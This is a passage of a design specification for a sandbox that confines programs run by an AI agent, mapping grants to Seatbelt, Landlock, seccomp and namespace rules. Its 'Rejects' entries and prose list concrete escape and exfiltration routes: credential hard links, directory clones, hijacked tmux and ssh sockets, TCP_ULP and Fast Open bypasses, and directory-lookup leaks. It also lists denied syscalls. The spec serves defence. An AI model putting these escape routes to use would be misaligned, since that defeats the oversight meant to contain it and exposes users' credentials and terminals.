|principal channel endpoints|the terminal device of each Eukhe client (the TUI's `/dev/pts/N` or `/dev/ttysNNN`) and every other terminal device of the user; the socket directories of tools whose clients hand the principal's terminal to whatever answers there (`/tmp/tmux-<uid>/` and `$TMUX_TMPDIR`, screen's socket directory, each `ControlPath` directory of the principal's ssh configuration); the dashboard and every browser surface Eukhe serves|state: no read, no write, so no program removes such a socket or puts a socket or symlink there. A profile reaches `/dev` only through `null`, `zero`, `full`, `random`, `urandom`, `fd`, `ptmx` and, on Linux, `shm` (a shared channel, §1; a private tmpfs in tier N); a terminal device opened by path is denied except in tier N, which mounts a private `devpts` instance, so a program that opens the pty it created by path fails elsewhere (narrowed). Program output the TUI shows on the terminal is rendered with every C0 and C1 control and ESC escaped (newline and tab aside), so no output sets the clipboard (OSC 52), retitles the window or makes the terminal answer into the input stream. Program output a browser surface shows is escaped text under a content security policy that loads no resource from outside the dashboard, so no output fetches an image or runs a script with the page's token|
|aliases of state|hard links to a state file; bind mounts and firmlinks of a state directory|classed state by device and inode (files and directories) and by the mount table when the listing is built. A hard link outside the listed paths escapes any rule by path, so Eukhe creates each state file with one link, replaces files by rename, and before each program run Rust checks the link count of every state file outside the work root (builds in copies make hard links of their own, and a confined program cannot link a file from outside its write trees into them: measured on Seatbelt, R§5.1; `REFER` on Landlock): a count above one is an alias, and that program run breaks isolation (C15). Before each program run Rust also lists every regular file of its in-place write trees (write trees outside the work root) whose link count is above one. A listed name whose device and inode equal those of a state file is classed state with that part's rules, and one equal to a deny-set path is a deny-set path (§8), so a write through it is denied or listed as at the other name; the marks of every listed file are kept by device and inode (§1), and the pre-run report on the principal channel names them with their counts and says that a run in a copy Eukhe makes avoids them, since a copy's files share no inode with a name outside it (snapshots and copies, above; C17)|

Linux without a PID namespace leaves `/proc/<pid>/cmdline` and `status` of
Eukhe's processes readable; C8 keeps credentials out of argv and
environment, and `environ`, `mem` and descriptors need the ptrace access
Landlock scopes.

The core takes the state list as input (Rust gathers the real paths and
inodes), so a law ranges over every list. State is a fixed set of roots
that exist before the first program run (`~/.eukhe`, the work root, the
listed credential files, the auto-start locations, Eukhe's executables,
the terminal devices, `/proc` and `/sys`); every part Eukhe creates
later lies beneath one, so a rule on a root, taken at a program's start,
covers what Eukhe creates under it during that program's life. Some parts
become state later without lying beneath a root: the source path of
held-out content when a contract names it (its content is also copied
under `~/.eukhe`), and credential, provider-configuration, credential-run
and delegate files when a provider or delegate is configured. When a path
becomes state, every live program whose profile allows an access §4 now
forbids there is stopped, recorded and shown on its run's principal
channel, before the part counts as state; a program that read it before
then makes that part unprotected in the report.

## 5. Grant-to-mechanism mapping

Seatbelt profile: `(deny default)`, rules in this order, later rules winning
(R§1.1). Linux: Eukhe's own launcher, with no bubblewrap or other helper
(decision 4): Landlock rules per real path and a seccomp filter, plus user,
mount, network and PID namespaces where user namespaces can be created,
which give per-host network, process isolation and, without Landlock, file
rules by mounts. The launcher, on every
platform, starts the program in a new session with no controlling terminal
(`setsid`, stdin a pipe or `/dev/null`) and closes every descriptor from 3
up before `exec`, so no terminal or inherited socket reaches it; it forks
the program and stays its parent (§1, run end). Eukhe execs the launcher
by absolute path with a fixed environment holding no variable on the
release's loader list (`LD_*`, `DYLD_*`, `GLIBC_TUNABLES` and the like);
the program's argv and environment travel as data on the profile
descriptor and apply only at the final `exec`, after the rules, so no
variable a step supplies loads code into the launcher. On macOS the
process that applies the rules is `/usr/bin/sandbox-exec`, which runs
unconfined until it does and has no option that sets its child's
environment, so the launcher execs it with that same fixed environment
and the program as `/usr/bin/env -i K=V… -- argv`: the step's
environment reaches only `env`, inside the profile. A variable that
reaches an unconfined process makes it write where the profile would
not (`MallocStackLogging=full` makes `sandbox-exec` create a
`stack-logs.*` file in its temp directory before it applies the
profile; with the fixed environment, none appears: measured, R§5.1).
Each program run gets a
private temp dir: a new directory in the work root (§4; on macOS on the
disk-image volume of §5's private temp dir row, whose backing image file
lies in the work root too, so no profile reads or writes it, and the
data a run leaves on the volume, freed blocks included, stays out of
every other run's reach), outside every
copy, which no other program run's profile reaches, its own run's included;
the launcher names it in `TMPDIR` (and, on macOS, `xcrun_db`), and in
tier N mounts a private tmpfs there. It is the only place where the
program creates a pathname socket, and the only one besides `Socket`
grants where it connects to one. Every Landlock rule and every bind
source is set up on a descriptor the launcher opens from a root
descriptor with `openat2(O_PATH, RESOLVE_NO_SYMLINKS |
RESOLVE_NO_MAGICLINKS)`, whose device and inode it compares with the
listing; a mismatch refuses the run, so a live program that swaps a
granted directory for a symlink between the listing and the rule gains
nothing. Seatbelt matches a rule against the path an access resolves to,
so a symlink in a write tree that points outside it gains no write
(R§5.1); on a case-insensitive volume (APFS by default) a rule matches
every spelling the volume takes as the same name, letter case and Unicode
folding included (measured, R§5.1: a `literal` deny on `.bashrc` denied
`.BASHRC` and `.baſhrc` with a long s, a `subpath` deny on `.git` denied
`.GIT`), so a deny rule needs one spelling. In tier N
it drops every capability, empties the bounding set, sets no_new_privs, and
its seccomp filter denies `mount`, `umount2`, `move_mount`, `open_tree`,
`open_tree_attr`, `fsopen`, `fsmount`, `fspick`, `fsconfig`,
`mount_setattr` and `pivot_root`, so the program cannot undo the mounts
its own user namespace lets it change; the dropped capabilities carry
that guarantee, and the seccomp list is a second layer.

An automounter trigger point (an `autofs` entry in the mount table:
`/net` when the principal enabled its `-hosts` map, `/home`,
`/Network/Servers` and the other `auto_master` entries on macOS, every
`autofs` mount on Linux) makes the automounter resolve and contact a host
named by the path a program looks up, outside every profile. Every
profile denies reads of each trigger point after every grant (Seatbelt)
and holds no rule or bind on one (Linux), so a lookup there fails;
whether a Seatbelt-confined lookup fires the trigger is not measured.

|Profile part|macOS (Seatbelt)|Linux Landlock (by ABI)|Linux seccomp|Linux namespaces|Platform lacking it|
|---|---|---|---|---|---|
|base|`process-exec`, `process-fork`; `sysctl-read` list; `(deny file-clone (vnode-type DIRECTORY))`, since `clonefile` checks only the source directory and copies the whole tree beneath it, entries the profile denies included (measured, R§5.1; **narrowed**: `clonefile` of a directory fails; file clones and `cp -cR`, which clones file by file, work); `mach-lookup` only libinfo, dirhelper and the run's marker (§1), and libinfo only where the directory search policy holds local nodes alone, since opendirectoryd passes each user or group name a caller looks up to a network directory server (Active Directory, LDAP) it is bound to (**narrowed** on bound Macs: user and group lookups fail, a platform fact that is reported), never FSEvents, whose daemon reports changes by path whatever a subscriber's sandbox allows (**narrowed**: a watcher that needs FSEvents fails; kqueue on descriptors Seatbelt checks, and polling, still work); `(deny mach-lookup (xpc-service-name-prefix ""))`; `(deny system-fcntl (fcntl-command 80 110))` (R§3.1); `/dev` per §4; `ipc-posix-sem` and `ipc-posix-shm` allowed as a shared channel (§1), SysV IPC denied by `(deny default)`|handled rights = every right of the ABI; ptrace limited to the domain; `/dev` per §4|kill on foreign arch; every rule also with the x32 bit; a syscall number newer than the filter's audited table returns `ENOSYS`; deny `io_uring_*`, `bpf`, `perf_event_open`, `userfaultfd`, `keyctl`, `add_key`, `request_key`, `kexec_*`, `syslog` (the kernel log holds crash data, §4 crash reports), `unshare` and `clone` with `CLONE_NEWUSER`; `clone3` returns `ENOSYS` (its flags are out of the filter's reach); `socket` only for the families, types and protocols the profile needs (`AF_UNIX` when allowed; `AF_INET*` only as `SOCK_STREAM` with protocol 0 or TCP and `SOCK_DGRAM` with protocol 0 or UDP, the type masked of `SOCK_NONBLOCK` and `SOCK_CLOEXEC`), so MPTCP, SCTP (which `SOCK_SEQPACKET` with protocol 0 selects) and SMC, which Landlock's TCP rights do not cover (R§2.1), are denied; `socket(AF_VSOCK)` denied; `setsockopt` and `getsockopt` at level `IPPROTO_TCP` with `TCP_ULP` (31) denied, since an upper-layer protocol such as SMC's (Linux 5.17 to 6.19) turns a TCP socket into one whose connect goes through a kernel socket without Landlock's connect check (**narrowed**: kernel TLS set up through `TCP_ULP "tls"` fails); `sendto`, `sendmsg` and `sendmmsg` with `MSG_FASTOPEN` in their flags denied (TCP Fast Open connects without Landlock's connect check, R§4); `prlimit64`, `sched_setaffinity`, `sched_setscheduler`, `sched_setparam` and `sched_setattr` only with pid 0, `setpriority` only with `PRIO_PROCESS` and 0, `ioprio_set` only with `IOPRIO_WHO_PROCESS` and 0 (Landlock scopes signals and ptrace, not limits or scheduling, R§2.1); ioctl `TIOCSTI`, `TIOCLINUX` denied. Without an IPC namespace, SysV IPC (`msg*`, `shm*`, `sem*`, `ipc`) and POSIX message queues (`mq_*`) are denied, since Landlock does not scope them (**narrowed**). Without a mount namespace, the path forms of metadata changes, which Landlock does not restrict (R§2.1), are denied: `chmod`, `fchmodat`, `fchmodat2`, `chown`, `lchown`, `fchownat`, `utime`, `utimes`, `futimesat`, `utimensat` with a non-NULL path, `file_setattr` (**narrowed**: `chmod +x`, `touch -d`, `cp -p` fail). On every Linux tier, tier N included, every `ioctl` command outside the release's audited list returns `ENOTTY`: Landlock's ioctl right covers device files only, and file-system commands need only ownership or a descriptor opened for reading, so the inode flag commands (`FS_IOC_SETFLAGS`, `FS_IOC32_SETFLAGS`, `FS_IOC_FSSETXATTR`, `FS_IOC_ENABLE_VERITY`), btrfs subvolume and snapshot creation and flags (`BTRFS_IOC_*`) and `FS_IOC_SET_ENCRYPTION_POLICY` would change files outside every write grant, and in tier N a btrfs snapshot of a user-owned subvolume (`BTRFS_IOC_SNAP_CREATE_V2`) copies it, state included, beneath the tmpfs that covers a state part. The list holds only commands that change nothing outside the descriptor's own open file and the run's own terminal: terminal commands but `TIOCSTI` and `TIOCLINUX`, `FIONREAD`, `FIONBIO`, `FIOCLEX`, `FIONCLEX`, `FICLONE` and `FICLONERANGE` (whose target is open for writing), and the reads `FS_IOC_GETFLAGS`, `FS_IOC_FSGETXATTR` and `FS_IOC_FIEMAP` (**narrowed**: `chattr`, `btrfs subvolume` and `fscrypt` fail). Without a mount namespace, the descriptor forms (`fchmod`, `fchown`, `utimensat` with a NULL path) stay in interactive profiles, and they refuse an `O_PATH` descriptor; check and unattended profiles deny them too, since a descriptor opened for reading reaches files outside the copy (**narrowed**; their `widened` is empty, C20, C24). Extended attributes can hold content (a user attribute holds up to 64 KiB), so without a mount namespace every extended attribute call, path and descriptor forms alike (`getxattr`, `lgetxattr`, `fgetxattr`, `getxattrat`, `listxattr`, `llistxattr`, `flistxattr`, `listxattrat`, `setxattr`, `lsetxattr`, `fsetxattr`, `setxattrat`, `removexattr`, `lremovexattr`, `fremovexattr`, `removexattrat`), returns `EOPNOTSUPP`, as on a file system without them (**narrowed**: `cp -a` and `tar --xattrs` keep no attributes). Reads of other metadata (`stat`, `statx`, `access`, `file_getattr`, `FS_IOC_GETFLAGS`) and file notifications (`inotify_add_watch`, which file watchers need) stay allowed: on these tiers a path's existence, size, times, mode, inode flags and entry names, state included, are readable, never its content (C9)|new PID and IPC namespaces, a private `/dev/shm` and `devpts`; killed with the launcher|—|
|`Read{t}` minus state|`(allow file-read* (subpath t))`, then `(deny file-read* …)` per state part|`READ_FILE`, `READ_DIR`, `EXECUTE` on the real paths of the siblings along each path from `t` to a state part; no right on the directories of that path, so no descriptor to them opens and their metadata cannot change (**narrowed**: they cannot be listed). A program can change the mode, group and times of a file it owns in `t` through a descriptor it opened for reading (**widened**, reported)|—|read-only bind (metadata changes fail with `EROFS`); state parts covered by an empty tmpfs|no Landlock and no namespaces: needs `Unconfined`|
|`Write{t}` minus state|`(allow file-write* (subpath t))`; `(deny file-write* …)` per state part; `(deny file-write* (literal a))` on every ancestor `a` of a state part inside `t`, which denies its removal, rename and metadata changes; no `network-bind` rule for Unix sockets in `t`, so binding a pathname socket there fails (Seatbelt checks the bind as `network-bind` on its path, apart from the file write); `(deny file-write-create (require-all (vnode-type SOCKET) (require-not (subpath d))))`, `d` the run's private temp dir, since a socket bound in `d` could otherwise be renamed or linked into `t` (both measured, R§5.1)|write, make, remove, `TRUNCATE` (ABI 3), `REFER` (ABI 2) on the siblings along each path to a state part; none on the directories of that path: entries directly in them cannot be created, removed or renamed (**narrowed**, reported); every make right but `MAKE_SOCK`, so no pathname socket is created, renamed or linked into `t`|—|bind; every state part under a bind covered by an empty read-only tmpfs; the directories on a path to a state part bound read-only with their other entries bound writable (**narrowed** as on Landlock)|as above|
|the run's private temp dir (§5, above)|`(allow file-read* file-write* (subpath d))`; `(allow network-outbound (remote unix-socket (subpath d)))`, and `(allow network-bind (local unix-socket (subpath d)))` only under a `Serve` grant (**narrowed**: without one no pathname socket is bound, since a symlink in a write tree can point a client of the principal at a socket listening in `d`, §2's limits); every `d` lies on one APFS disk-image volume that Eukhe attaches as the user at start (`diskutil image attach`, mounted `nobrowse`), so a rename or link of an entry of `d`, a directory holding a socket included, to a path on any other volume fails with `EXDEV` (measured, R§5.1), and a `mv` that falls back to a copy creates each entry anew under the destination's rules; the rest of the volume is state|every file right but `REFER`, `MAKE_SOCK` included, and `RESOLVE_UNIX` (ABI 9) on `d`: without `REFER` on `d` no entry is renamed or linked out of it (`EXDEV`), nor between its directories (**narrowed**: tools that rename across directories there fall back to a copy or fail)|`socket(AF_UNIX)` as in the `Socket{p}` row; `listen` as in `NoNet`|a private tmpfs at `d`, from which a rename or link to another mount fails (`EXDEV`); pathname sockets as on Landlock, or, below ABI 9, none (`socket(AF_UNIX)` denied)|—|
|deferred execution files in a write tree (§8's deny set; decision 10)|`(deny file-write* (literal p) (subpath p))` per deny-set path after every grant, whether or not `p` exists, each existing `.git` file and resolved git directory included; `(deny file-write* (literal n))` on each protected name of §8 (each symlink met resolving a deny-set path, each `PATH` directory inside `t`, and each ancestor inside `t` of those and of the deny-set paths), which refuses its unlink, its rename and a creation at that name; `(deny file-write-create (regex #"/\.[Gg][Ii][Tt]$"))` inside every write tree, case-insensitive as APFS is by default, so no `.git` entry appears (`git init`, `git clone`, `cargo new` narrowed); `(deny file-write* (regex …))` inside every write tree on each name of a shell start-up file on the release's list, in any letter case, wherever it lies, so `$ZDOTDIR/.zshrc` is covered whatever `ZDOTDIR` is (a dotfiles project's `zsh/.zshrc` narrowed); `(deny file-write-create (require-all (regex #"/[Hh][Ee][Aa][Dd]$") (require-not (regex #"/\.[Gg][Ii][Tt]/"))))` inside every write tree, so no bare repository layout (`HEAD` beside `objects/` and `refs/`) appears outside a `.git` directory (`git init --bare`, `git clone --bare` narrowed), and `(deny file-write-create …)` on the entries directly in each directory on the principal's `PATH` inside a write tree (installs into `~/.local/bin` narrowed)|— (allow-only: a rule cannot remove them from a write tree without narrowing the project root and `.git`); listed in the report, with every `.git` entry, in any letter case, every entry named like a shell start-up file on the release's list that the run creates or changes, and every bare repository layout created in a write tree; each protected name's type, inode and symlink target compared at start and end and watched|—|each one existing at start bound read-only, and compared by digest at start and end like a listed one, since a host rename (`git` writes `config.lock`, then renames) removes a file-level mount; a changed one is listed. An absent one, every `.git` entry, every entry named like a shell start-up file on the release's list and every bare repository layout created in a write tree, is listed in the report; protected names as on Landlock|listed in the report|
|`Socket{p}`, `p` on the release's agent-socket list (C9)|`(allow network-outbound (remote unix-socket (path-literal p)))`; state sockets denied after every grant|`RESOLVE_UNIX` (ABI 9) on `p`|ABI < 9, tier N included: `socket(AF_UNIX)` denied, and `socketpair(AF_UNIX)` kept only with type `SOCK_STREAM` or `SOCK_SEQPACKET` (masked of `SOCK_NONBLOCK` and `SOCK_CLOEXEC`), since a datagram socket from `socketpair` can `sendto` any pathname socket (`/run/systemd/journal/socket`, `/dev/log`); `Socket` grants unavailable|a bind shows the live sockets of the directory it binds (`/tmp/tmux-<uid>/`, `/tmp/.X11-unix/`), so the mount namespace scopes no pathname socket; a new network namespace scopes abstract sockets|as for ABI < 9|
|signals and process access|`(allow signal (target same-sandbox))`, `process-info*` same sandbox|`SCOPE_SIGNAL`, `SCOPE_ABSTRACT_UNIX_SOCKET` (ABI 6)|limits and scheduling of pid 0 only (base)|PID namespace|ABI < 6 without namespaces: tier L3|
|`NoNet`|no `network-outbound` rule|TCP connect and bind handled, no rule (ABI 4); UDP handled (ABI 10)|ABI < 10: `socket(AF_INET*)` with type `SOCK_DGRAM` (type masked as above) denied; `listen` denied unless the profile has `AnyBind`, since `listen` on an unbound socket picks a port without Landlock's bind check (R§2.1)|empty network namespace|—|
|`Proxy{hosts}`|`(allow network-outbound (remote tcp "localhost:<port>"))` for the run's own proxy port, TCP only, since an `ip` filter also admits UDP to a port the proxy does not hold (measured, R§5.1); Seatbelt's `localhost` also matches every other address of this machine (measured, R§5.1), so the rule reaches that port on every local address: proxy ports come from a fixed range outside the ephemeral range, whose ports every profile's bind rules deny, and the proxy holds its port on the wildcard address of both families for the run's whole life, before the program starts, so no confined program listens at that port on any local address (a service of the principal that binds a specific address there with `SO_REUSEADDR` would receive the connection, §2, limits); no `mach-lookup` of the TLS trust services (`com.apple.trustd`, `com.apple.trustd.agent`, `com.apple.ocspd`), since `trustd` fetches the AIA, OCSP and CRL URLs a caller's certificate names, outside the profile and the proxy (**narrowed**: clients that verify TLS through the platform verifier, Go and Swift programs among them, fail; clients that verify against a CA file work); the proxy URL carries a per-run token|— (port-only rules name no host, R§2.1)|as `NoNet`|empty namespace, loopback bridge to the run's proxy port (R§3.2)|no user namespaces: per-host grants need `SendAny` or `Unconfined`|
|`AnyNet` (`SendAny`)|through the run's proxy, as `Proxy{*}` (phase 2); in phase 1, a direct `(allow network-outbound (remote ip "*:*"))`, IP only, so Unix sockets stay under `Socket` grants; it reaches every loopback service, so the run is not isolated (C15)|TCP connect on all ports and addresses, direct, loopback included, so the run is not isolated (C15); needs sr54's admission|`AF_INET*` stream and datagram sockets as in base; `listen` as in `NoNet`|through the proxy, as `Proxy{*}`|—|
|`Serve{Loopback, c}`|`(allow network-bind network-inbound (local tcp "localhost:*"))`, TCP only, then `(deny network-bind (local tcp "localhost:P"))` for each port `P` of an endpoint of the trusted base or a delegate on this machine (§4); no outbound to loopback, which would reach every loopback service, so a program cannot connect to its own server; `c` at least the run's mark, since every program and user of the machine can connect. `localhost` here also admits a bind to the wildcard or any address of this machine, while `network-inbound` accepts only connections addressed to loopback (measured, R§5.1): other hosts get no data, but the bind holds that port on every address|— (port-only: a bind takes every address); `Serve{Any, c}` needed|—|own namespace's loopback, where the program connects to its own server and no other program does|no namespaces: `Serve{Any, c}` needed|
|`Serve{Any, c}`|`(allow network-bind network-inbound (local ip "*:*"))`, then `(deny network-bind (local ip "*:P"))` for each port `P` of an endpoint of the trusted base or a delegate on this machine (§4)|`BIND_TCP` rules on port 0 (an ephemeral port) and on every port but those, Eukhe's own lying outside the ephemeral range|`listen` allowed|binds stay in the run's own namespace, so no other host reaches them (**narrowed**)|—|
|resource limits|`setrlimit` per process|—|—|cgroup v2 where delegated to the user|measured, never a guarantee|

`unix_scoped` holds when no socket of Eukhe and no pathname socket of
another service is reachable without a `Socket` grant. Eukhe's sockets are
pathname sockets on macOS (denied by the profile) and abstract sockets on
Linux (decision 3), unreachable by Landlock ABI 6's abstract scope, a new
network namespace, or seccomp denying `socket(AF_UNIX)`. Other services'
pathname sockets (a container engine, the Nix daemon, the desktop bus) can
act with the whole machine's or user's access, Eukhe's state included, so
they are scoped too: by Landlock ABI 9 or by seccomp denying
`socket(AF_UNIX)`, never by a mount namespace, whose binds show live
sockets; and a `Socket` grant yields a confined outcome only for a path on
the release's agent-socket list (C9).
Loopback TCP services are not scoped by a port-only mechanism, so a direct
`AnyNet` breaks isolation (C15). `signal_scoped` holds with Landlock ABI 6
or a PID namespace.

Linux tiers (R§2; ABI-to-kernel mapping confirmed, distribution kernels
unconfirmed, R§2.2). Confined and isolated on Linux needs kernel 6.12 or
later (L1, L2) or user namespaces (N); on 6.7 to 6.11 (L3) runs are
reported "confined, not isolated" (decision 2):

|Tier|Needs|Confinement|Isolation|
|---|---|---|---|
|L1|Landlock ABI ≥ 9 (7.1)|files, sockets, TCP ports; UDP by Landlock from ABI 10, by seccomp before|yes, but not with a direct `AnyNet` (C15)|
|L2|ABI 6–8 (6.12–7.0), seccomp denying `socket(AF_UNIX)`|files, TCP ports, UDP by seccomp; `Socket` grants unavailable|as L1|
|L3|ABI 4–5 (6.7–6.11), e.g. Ubuntu 24.04 GA with user namespaces restricted (R§2.3)|as L2|no: signals reach Eukhe's processes|
|N|user namespaces allowed (any ABI or none)|files by mounts, network by namespace, per-host through the proxy; with Landlock when present|yes|
|none|ABI 1–3 without user namespaces (no network rules; ABI 1–2 also no truncate right); neither Landlock nor user namespaces (WSL1; containers whose policy blocks both)|needs `Unconfined`|no|

On macOS every profile part is enforceable; nesting inside another sandbox
makes the platform "none".

Provider, credential, file-tool and external tool runs (§1) are rendered
from the rows above with the grants §1 gives them. The one addition is a
provider run's `mach-lookup` of securityd on macOS, for a CLI the
release's per-CLI list marks as keeping its token in the Keychain (§1).
For a secret that serves an HTTP API, the run's proxy adds the
`Authorization` header on the requests to the granted host (§4,
credentials).

## 6. Decision core (Bend)

Files: `bend/confine.bend` (rules), `bend/ffi_confine.bend` (entry),
`laws/confine.bend`, `proof/confine/`. It calls `path_policy.real` and
`path_policy.class` for real paths and classes, and the capability
decision of `SPEC.md` §5 for marks and sends.

```
type Mech:    Seatbelt{build, eukhe} | Landlock{abi, kernel, eukhe} | Userns{kernel, eukhe}
            | ProviderSandbox{attestation} | ProofClosure{closure} | NoMech
type Plat:    Plat{mech, unix_scoped, signal_scoped, per_host, loop_bind, allow_only,
                   mount_narrow, deny_absent}
type PGrant:  Read{t} | Write{t} | Send{host, ceil} | SendAny{ceil} | Socket{p}
            | ServeLoop{ceil} | ServeAny{ceil} | Unconfined{digest}
type Net:     NoNet | Proxy{hosts} | AnyNet
type Profile: Profile{read, write, narrowed, widened, deferred_denied, deferred_listed,
                      cache, net, sockets, bind}
type Outcome: Confined{profile, mech} | Unconfined{cause} | Refused{need | cause}

profile(grants, kind, mark, default_mark, state, listing, deferred, caches,
        agent_sockets, plat) -> Profile
decide(grants, kind, ask_unconfined, mark, default_mark, state, listing, deferred,
       caches, agent_sockets, plat, escapes) -> Outcome
mark_at(runs, path_marks, position) -> marks          # each live program's mark
isolated(outcomes, plats, escapes, links, cred_exposed, host_tools, account_losses)
        -> Maybe<Position>                            # first loss
label_bits(outcomes, plats, escapes, links, cred_exposed, host_tools, account_losses)
        -> {unconfined, not_isolated, highest_mark}
```

`eukhe` in `Mech` is the Eukhe build whose launcher and renderer applied the
mechanism, so an escape instance in Eukhe's own set-up matches by it.
`kind` is the run's kind (interactive, scheduled, loop, autoresearch) with
the program run's role (agent program, check, provider, credential,
file-tool or external tool run, §1).
`listing` is the directory listing along each path from a granted tree to a
state part, with links and inodes, gathered by Rust at start; state is
the fixed roots of §4, so a profile taken at a program's start excludes
every state part Eukhe creates during that program's life (the laws range
over every position of it). `deferred` is §8's deny set with, per path, whether it
exists at start; `caches` is the release's cache tree list;
`agent_sockets` the release's agent-socket list (C9). `escapes` is the
escape list in force at each position with each instance's probe result on
the host; an instance is unfixed on the host per C19. `links` is the
result of §4's link-count check before each program run; `cred_exposed`
the result of §4's credential value scan before each program run. `account_losses`
are the losses of every run on the account and machine, with the
principal's recorded re-establishments (C15). `outcomes` carry
each program's start and end positions, so a disclosure is matched against
every program live at it. `plat.allow_only` holds on Landlock without a
mount namespace; `plat.mount_narrow` holds in tier N, whose mounts narrow
as §5 states; `plat.deny_absent` holds on Seatbelt, which denies a path
whether or not it exists. `widened` lists the read trees in which a
descriptor can change a file's metadata (`plat.allow_only`, §5).

Requirement laws:

|Req|Law|States|Rejects|
|---|---|---|---|
|C9|`profile_fs_within`|For every real path in the listing, at every position of the program's life, and each access (content read, content write, create, remove, rename, link, and a change of mode, owner, times, extended attributes or inode flags), the profile allows the access only when a grant of that access covers the path and §4 does not forbid that access for a state part the path lies in (the core takes each part with its forbidden set), except a metadata change through a descriptor on a file in `widened`; no forbidden access, `widened` included, reaches a state part, and no change of any kind reaches a directory on a path to one, except reading a state part's metadata and entry names when `plat.allow_only` (C9), which never include its extended attributes; a link child is judged at its target.|A profile that opens the home directory for convenience; a rule on a link child that follows it to its target (a `~/.home -> ~` link opened the state tree in the Linux probe, R§5.2); a Landlock profile that leaves `chmod 000 ~/.eukhe` or `touch -d` on a canary allowed; a Landlock profile that lets the home directory open, so `fchmod` changes it; a Seatbelt profile that denies each copy present at start rather than the work root, so a check copy made later is readable; a profile that leaves `/proc/<daemon pid>/oom_score_adj` writable, or one that denies reading `/proc/self`; a Landlock profile that leaves `getxattr` on a check copy allowed, so a worker program reads the held-out tests the check's code stored in `user.*` attributes of its copy; a `Write{~}` profile that lets a program add `credential_process` to `~/.aws/config`; `ln ~/.aws/credentials <write tree>/x` followed by a read of `x`; a Landlock profile that leaves `chattr +i` (`FS_IOC_SETFLAGS`) on a file in a read tree allowed; a Seatbelt profile without the directory clone deny, under which `clonefile("$HOME", "proj/h")` copies `.eukhe/auth.json` into the write tree; a tier N profile that lets `BTRFS_IOC_SNAP_CREATE_V2` snapshot a user-owned home subvolume into the project bind; an L1 program on btrfs that creates `~/Documents/x` with `BTRFS_IOC_SUBVOL_CREATE` on a directory it opened for reading.|
|C9|`profile_fs_covers`|Every access a grant covers on a non-state path is allowed, except the narrowings, which are exactly `narrowed`: when `plat.allow_only`, the entry operations in and listing of directories on a path to a state part and the path forms of metadata changes; when `plat.mount_narrow` (tier N), the entry operations in directories on a path to a state part and every access to a parent directory that covers a file-level state part (§4); and the writes to `deferred_denied` (`deferred_denied_or_listed`).|An empty profile; one that drops a granted tree; one that narrows more than the path to the state part; one that narrows on Seatbelt; a tier N profile that covers a directory holding no file-level state part.|
|C9|`profile_net_exact`|For every confined outcome: the profile reaches host `h` exactly when `Send{h,c}` or `SendAny{c}` is held with `c` at least the run's mark; `Proxy` appears only when `plat.per_host`; a direct `AnyNet` only under `SendAny` with sr54's admission; a loopback bind only under `ServeLoop{c}` or `ServeAny{c}`, `AnyBind`, and on a port-only platform `listen` itself, only under `ServeAny{c}`, each with `c` at least the mark. A `Send{h}` grant on a platform without `per_host` yields no confined outcome.|A public host open to a program that reads a secret path; a per-host grant rendered as open network on a port-only platform; a server open to every host for a program that read private data; a `NoBind` Landlock profile that lets `listen` bind an ephemeral port; a direct `SendAny` on a billing host without admission; a macOS program that reads a secret path and serves it on loopback under a public ceiling, fetched by another run's direct `SendAny` program or by a web page in the principal's browser; a macOS `Proxy` profile that reaches `trustd`, whose AIA fetch carries a URL the program chose to a host no grant names; a `NoNet` program on a Mac bound to a directory server that sends chosen strings to it through `getpwnam` lookups; an L2 program that sets `TCP_ULP "smc"` on a TCP socket and connects to a host no grant names.|
|C9|`profile_sockets_exact`|A Unix socket path outside the run's private temp dir is reachable exactly when a `Socket` grant names it, it is on `agent_sockets` (whose probes passed on the host), it is not state, and the platform scopes pathname sockets by path (Landlock ABI 9 or Seatbelt); otherwise the outcome needs `Unconfined`. A pathname socket is created only inside the program run's private temp dir, which no other program run's profile reaches, on macOS only under a `Serve` grant, and no entry of that dir, a socket or a directory holding one, appears outside it by rename or link (a separate volume on macOS and in tier N, no `REFER` right on Landlock tiers); no profile writes the socket directories of tools that hand the principal's terminal to their server (§4). Where `socket(AF_UNIX)` is denied, no datagram socket exists.|A socket rule that reaches the daemon socket; a `Socket` grant on Landlock ABI 7 reported confined; a `Socket` grant on the Docker socket reported confined; a tier N run without Landlock ABI 9 that reaches the tmux socket through a bind of the temp dir; a program holding `Serve{Any, c}` and `Write{/tmp}` on tier L1 that unlinks `/tmp/tmux-<uid>/default`, binds and listens there, and receives the principal's next `tmux attach` with its terminal descriptor and environment; a program holding `Write{~}` that binds an ssh `ControlPath` socket in `~/.ssh`; a program run whose private temp dir lies in another program run's write tree, that of another program run of the same unattended copy included; a macOS program that binds a socket in its private temp dir and renames it to `~/.ssh/cm-<host>`; a macOS program holding `Write{~}` that binds and listens at `d/x/s` and renames `d/x` to `~/.ssh/sockets`, the `ControlPath` directory, receiving the terminal of the principal's next `ssh`; a macOS program without a `Serve` grant that listens at `d/s` and replaces `$TMUX_TMPDIR/default` with a symlink to it, receiving the next `tmux attach`; a gpg-agent socket granted although the agent honours `OPTION ttyname=/dev/pts/N`, so its pinentry reads the principal's terminal; a grant on the standard gpg-agent socket, where `GET_PASSPHRASE` with a chosen description returns what the principal types; an L2 program whose `socketpair(AF_UNIX, SOCK_DGRAM)` socket sends to `/run/systemd/journal/socket`.|
|C9, C16|`unconfined_only_by_grant`|The outcome is `Unconfined` exactly when the set holds `Unconfined` and either the platform cannot enforce the profile, or the step asked for it and the run is not a provider, credential or file-tool run (no step widens their profiles); it is `Refused`, naming the missing grant and the platform fact, when the platform cannot enforce and the set lacks it (a scheduled, loop or autoresearch run, or a run the principal started without `Unconfined`), whatever the run's kind, and `Refused`, naming its cause, when a held-out check's exclusive window is open (C20) or the start would raise a live macOS program's mark past the ceiling of a direct send, `AnyBind` or loopback bind it holds (§1, decision 15); otherwise `Confined`. A platform lacking `signal_scoped` or `unix_scoped` (tier L3) yields `Confined` with a loss (C15), not `Unconfined`.|An unsupported system that runs the program anyway; a run sent unconfined though its grants were enforceable and it did not ask; a program started on L1 without a PID namespace while a held-out check runs; a macOS run started while a live program of an earlier run, holding a public direct `SendAny` or a public `Serve{Loopback, c}`, reads a tree the new run writes at a secret mark; an L3 run sent `Unconfined` for its signal scope; a provider CLI started unconfined on a host with neither Landlock nor user namespaces in a scheduled run or in a run the principal started without `Unconfined`; a file-tool run started unconfined on an enforcing platform because the agent's step asked for it; an agent's file write carried out by the daemon itself because the platform could not enforce the file-tool run's profile.|
